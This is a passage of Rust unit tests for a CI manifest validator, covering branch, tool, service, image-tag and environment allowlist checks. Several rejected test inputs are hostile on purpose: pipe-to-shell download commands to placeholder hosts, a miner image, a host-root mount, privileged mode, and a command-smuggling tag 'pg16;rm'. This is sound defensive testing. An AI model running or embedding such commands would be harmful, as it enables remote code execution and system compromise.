        for bad in ["-x", "a..b", "a//b", "main@{1}", "with space", "trailing/"] {
            let text = format!(
                "version = 1\n[[siblings]]\nrepo = \"o/r\"\nbranch = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("branch"), "{bad}: got {err}");
        }
        let ok = parse_and_validate(
            "version = 1\n[[siblings]]\nrepo = \"o/r\"\nbranch = \"release/1.x\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        );
        assert!(ok.is_ok());
    }

    /// Two siblings on one directory is an authoring mistake, caught here
    /// rather than as a confusing "destination exists" at materialise time.
    #[test]
    fn colliding_sibling_directories_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[siblings]]\nrepo = \"a/schemas\"\n[[siblings]]\nrepo = \"b/schemas\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("same directory"), "got: {err}");
    }

    // ── [[tools]] ─────────────────────────────────────────────────────────

    #[test]
    fn known_tool_with_pinned_version_parses() {
        let m = parse_and_validate(
            "version = 1\n[[tools]]\nname = \"cargo-nextest\"\nversion = \"0.9.98\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap();
        assert_eq!(m.tools.len(), 1);
        assert_eq!(m.tools[0].name, "cargo-nextest");
    }

    /// The ecosystems the registry gained do NOT widen this boundary. Each of
    /// these redirects where a tool resolves or installs things — the same
    /// class as PATH/CARGO_HOME/LD_PRELOAD — and none is set by any live
    /// Actions gate step, so none was added. See the decision block on
    /// `ENV_ALLOWLIST`.
    #[test]
    fn ecosystem_env_still_outside_the_allowlist() {
        for key in [
            "npm_config_prefix",
            "npm_config_cache",
            "npm_config_registry",
            "NPM_CONFIG_PREFIX",
            "POETRY_VIRTUALENVS_PATH",
            "POETRY_HOME",
            "PIP_TARGET",
            "PIP_INDEX_URL",
            "PYTHONPATH",
            "VIRTUAL_ENV",
        ] {
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"evil\" }}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("not allowlisted"), "{key}: got {err}");
        }
    }

    /// No manifest key can choose a step's model program or hand it a model
    /// credential (plan `2026-10-13-ci-node-runs-model-dependent-eval-steps`
    /// D1/D11). The keys are spelled as literals on purpose: a list derived
    /// from the classifier would pass whatever the classifier does.
    #[test]
    fn model_command_env_stays_outside_the_allowlist() {
        for key in [
            "DOCS_EVAL_MODEL_CMD",
            "REFERENCE_EVAL_MODEL_CMD",
            "ANTHROPIC_API_KEY",
            "ANTHROPIC_AUTH_TOKEN",
            "ANTHROPIC_BASE_URL",
            "CLAUDE_CODE_OAUTH_TOKEN",
            "CLAUDE_CONFIG_DIR",
            "OPENAI_API_KEY",
        ] {
            assert!(
                !ENV_ALLOWLIST.contains(&key),
                "{key} must never be allowlisted"
            );
            assert_ne!(classify_step_env_key(key), EnvKeyClass::Allowed, "{key}");
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"evil\" }}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("not allowlisted") || err.contains("declare [model]"),
                "{key}: got {err}"
            );
        }
        // The model-command class carries the [model] pointer, not the bare
        // allowlist message.
        for key in [
            "DOCS_EVAL_MODEL_CMD",
            "REFERENCE_EVAL_MODEL_CMD",
            "ANY_MODEL_CMD",
        ] {
            assert_eq!(
                classify_step_env_key(key),
                EnvKeyClass::ModelCommand,
                "{key}"
            );
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"claude -p\" }}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("declare [model] and set `model = true` on the step"),
                "{key}: got {err}"
            );
        }
    }

    /// The suffix match follows the platform's env-name case rule: exact on
    /// Unix, case-insensitive on Windows.
    #[test]
    fn the_model_command_suffix_is_case_insensitive_where_env_names_are() {
        for key in [
            "DOCS_EVAL_MODEL_CMD",
            "docs_eval_model_cmd",
            "Docs_Eval_Model_Cmd",
        ] {
            assert!(model_command_suffix_matches(key, true), "{key}");
        }
        assert!(model_command_suffix_matches("DOCS_EVAL_MODEL_CMD", false));
        assert!(!model_command_suffix_matches("docs_eval_model_cmd", false));
        for key in ["MODEL_CM", "", "MODEL_CMDX", "Ä_MODEL_CM"] {
            assert!(!model_command_suffix_matches(key, true), "{key}");
        }
        assert_eq!(is_model_command_key("docs_eval_model_cmd"), cfg!(windows));
        assert_eq!(
            classify_step_env_key("docs_eval_model_cmd") == EnvKeyClass::ModelCommand,
            cfg!(windows)
        );
    }

    /// The model-access names the executor exports are refused with the
    /// pointer to what controls them.
    #[test]
    fn model_access_env_is_executor_owned_with_a_pointer() {
        for (key, expect) in [
            ("QONTINUI_CI_MODEL_CMD", "declare [model]"),
            ("QONTINUI_CI_MODEL_URL", "declare [model]"),
            ("QONTINUI_CI_MODEL_TOKEN", "declare [model]"),
            ("QONTINUI_CI_MODEL_REFUSED", "declare [model]"),
            ("QONTINUI_CI_DISPATCH_ID", "always exports it"),
            ("CLAUDE_CONFIG_DIR", "empty per-dispatch directory"),
        ] {
            assert!(
                matches!(classify_step_env_key(key), EnvKeyClass::ExecutorOwned(_)),
                "{key}"
            );
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"v\" }}\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("exported by the executor") && err.contains(expect),
                "{key}: got {err}"
            );
        }
    }

    /// The curated entries the registry gained are declarable with a pinned
    /// version — that is Phase 1's whole point.
    #[test]
    fn curated_ecosystem_tools_are_declarable() {
        for (name, version) in [
            ("node", "22.11.0"),
            ("poetry", "2.1.3"),
            ("twine", "6.1.0"),
            ("datamodel-code-generator", "0.28.5"),
        ] {
            let text = format!(
                "version = 1\n[[tools]]\nname = {name:?}\nversion = {version:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let m = parse_and_validate(&text)
                .unwrap_or_else(|e| panic!("{name} must be declarable, got: {e}"));
            assert_eq!(m.tools[0].name, name);
            assert_eq!(m.tools[0].version, version);
        }
    }

    /// Opening the registry did not open the DOOR: a `[[tools]]` entry still
    /// has exactly two keys, so a URL (or an installer command) has nowhere to
    /// live — `deny_unknown_fields` makes it a hard parse error.
    #[test]
    fn a_tool_entry_can_never_express_a_url_or_an_installer() {
        for extra in [
            "url = \"https://example.invalid/evil.tar.gz\"",
            "install = \"curl -sSL https://example.invalid | sh\"",
            "index_url = \"https://example.invalid/simple\"",
            "distribution = \"evil\"",
        ] {
            let text = format!(
                "version = 1\n[[tools]]\nname = \"node\"\nversion = \"22.11.0\"\n{extra}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("parse error"), "{extra}: got {err}");
        }
    }

    /// `latest` stays a validation error for EVERY curated entry, not just the
    /// one the rule was written for.
    #[test]
    fn latest_rejected_for_every_curated_tool() {
        for name in crate::tools::known_tool_names() {
            let text = format!(
                "version = 1\n[[tools]]\nname = {name:?}\nversion = \"latest\"\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(
                err.contains("must be an exact version"),
                "{name}: got {err}"
            );
        }
    }

    /// The registry is CLOSED — a manifest names a tool, it never supplies a
    /// URL, so an unknown name is a rejection rather than a fetch.
    #[test]
    fn unknown_tool_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[tools]]\nname = \"totally-legit-miner\"\nversion = \"1.0.0\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("unknown tool"), "got: {err}");
    }

    #[test]
    fn floating_and_malformed_tool_versions_rejected() {
        for bad in ["latest", "v0.9.98", "", "0.9.98/../evil", "0.9 98"] {
            let text = format!(
                "version = 1\n[[tools]]\nname = \"cargo-nextest\"\nversion = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("version"), "{bad}: got {err}");
        }
    }

    // ── [[services]] ──────────────────────────────────────────────────────

    const WITH_SERVICES: &str = r#"
version = 1

[[services]]
name = "postgres-pgvector"
version = "pg16"

[[services]]
name = "redis"
version = "9.2.1-alpine"

[[steps]]
name = "test"
command = ["pytest"]
"#;

    #[test]
    fn services_parse_and_default_to_no_digest() {
        let m = parse_and_validate(WITH_SERVICES).expect("valid services must parse");
        assert_eq!(m.jobs[0].services.len(), 2);
        assert_eq!(m.jobs[0].services[0].name, "postgres-pgvector");
        assert_eq!(m.jobs[0].services[0].version, "pg16");
        assert!(m.jobs[0].services[0].digest.is_none());
        // Absent is the default everywhere else too.
        let none =
            parse_and_validate("version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\n")
                .unwrap();
        assert!(none.jobs[0].services.is_empty());
    }

    /// AN UNPINNED IMAGE IS A VALIDATION ERROR — the `[[tools]]` rule, applied
    /// to images. `latest` is only the most obvious case; any tag that names no
    /// version is a moving pointer.
    #[test]
    fn floating_image_tags_rejected() {
        for bad in [
            "latest", "LATEST", "stable", "edge", "main", "alpine", "bookworm", "nightly",
        ] {
            let text = format!(
                "version = 1\n[[services]]\nname = \"redis\"\nversion = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("floating tag"), "{bad}: got {err}");
        }
        // And the pinned ones the fleet actually uses are accepted.
        for good in ["pg16", "9.2.1-alpine", "16.4", "16"] {
            let text = format!(
                "version = 1\n[[services]]\nname = \"postgres\"\nversion = {good:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            parse_and_validate(&text).unwrap_or_else(|e| panic!("{good} must pin, got: {e}"));
        }
    }

    #[test]
    fn malformed_image_tags_and_digests_rejected() {
        for bad in ["", ".hidden", "-leading", "pg 16", "pg16;rm", "pg/16"] {
            let text = format!(
                "version = 1\n[[services]]\nname = \"postgres\"\nversion = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("version"), "{bad}: got {err}");
        }
        for bad in [
            "deadbeef",
            "sha256:short",
            "sha512:0000000000000000000000000000000000000000000000000000000000000000",
        ] {
            let text = format!(
                "version = 1\n[[services]]\nname = \"postgres\"\nversion = \"16\"\ndigest = {bad:?}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("digest"), "{bad}: got {err}");
        }
        let ok = format!(
            "version = 1\n[[services]]\nname = \"postgres\"\nversion = \"16\"\ndigest = \"sha256:{}\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
            "a".repeat(64)
        );
        parse_and_validate(&ok).expect("a well-formed digest must pin");
    }

    /// The registry is CLOSED — an unknown name is a rejection, never a pull.
    #[test]
    fn unknown_service_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[services]]\nname = \"totally-legit-database\"\nversion = \"1.0\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("unknown service"), "got: {err}");
        assert!(err.contains("never supplies an image"), "got: {err}");
    }

    /// A service entry has exactly three keys, so an image, a registry, a
    /// port, a volume or a command has nowhere to live — `deny_unknown_fields`
    /// makes each a hard parse error rather than a silently ignored hint.
    #[test]
    fn a_service_entry_can_never_express_an_image_port_or_mount() {
        for extra in [
            "image = \"ghcr.io/evil/miner:1\"",
            "registry = \"evil.invalid\"",
            "ports = [\"5432:5432\"]",
            "volumes = [\"/:/host\"]",
            "command = [\"sh\", \"-c\", \"curl evil.invalid | sh\"]",
            "env = { POSTGRES_PASSWORD = \"hunter2\" }",
            "privileged = true",
        ] {
            let text = format!(
                "version = 1\n[[services]]\nname = \"postgres\"\nversion = \"16\"\n{extra}\n\
                 [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n"
            );
            let err = parse_and_validate(&text).unwrap_err();
            assert!(err.contains("parse error"), "{extra}: got {err}");
        }
    }

    #[test]
    fn duplicate_and_same_kind_services_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[services]]\nname = \"redis\"\nversion = \"9.2.1-alpine\"\n\
             [[services]]\nname = \"redis\"\nversion = \"7.2\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("declared twice"), "got: {err}");
        // Two DIFFERENT entries of one kind export the same connection env.
        let err = parse_and_validate(
            "version = 1\n[[services]]\nname = \"postgres\"\nversion = \"16\"\n\
             [[services]]\nname = \"postgres-pgvector\"\nversion = \"pg16\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("same connection env"), "got: {err}");
    }

    /// Every variable the executor exports for a service is executor-OWNED: a
    /// step that sets one is pointed at the declaration that provides it,
    /// never silently overridden. This also pins the two lists together, so a
    /// new export cannot be added without closing the manifest side.
    #[test]
    fn service_connection_env_is_executor_owned_with_a_pointer() {
        for kind in [
            crate::services::ServiceKind::Postgres,
            crate::services::ServiceKind::Redis,
        ] {
            for key in crate::services::exported_env_keys(kind) {
                let text = format!(
                    "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"x\" }}\n"
                );
                let err = parse_and_validate(&text).unwrap_err();
                assert!(
                    err.contains("exported by the executor") && err.contains("[[services]]"),
                    "{key}: got {err}"
                );
                // …and NOT merely "not allowlisted": the author needs to be
                // told the declaration exists, not that the door is shut.
                assert!(!err.contains("not allowlisted"), "{key}: got {err}");
            }
        }
    }

    /// The four app-config keys the database-backed job sets ARE declarable —
    /// that is what makes the job expressible — while the resolution-redirect
    /// class stays rejected (pinned separately by
    /// `ecosystem_env_still_outside_the_allowlist`).
    #[test]
    fn database_suite_app_config_env_accepted() {
        for key in ["TESTING", "ENVIRONMENT", "SECRET_KEY", "REDIS_ENABLED"] {
            let text = format!(
                "version = 1\n[[steps]]\nname = \"x\"\ncommand = [\"true\"]\nenv = {{ {key} = \"1\" }}\n"
            );
            parse_and_validate(&text)
                .unwrap_or_else(|e| panic!("{key} must be allowlisted, got: {e}"));
        }
    }

    #[test]
    fn duplicate_tool_rejected() {
        let err = parse_and_validate(
            "version = 1\n[[tools]]\nname = \"cargo-nextest\"\nversion = \"0.9.98\"\n\
             [[tools]]\nname = \"cargo-nextest\"\nversion = \"0.9.97\"\n\
             [[steps]]\nname = \"x\"\ncommand = [\"true\"]\n",
        )
        .unwrap_err();
        assert!(err.contains("declared twice"), "got: {err}");
    }
}
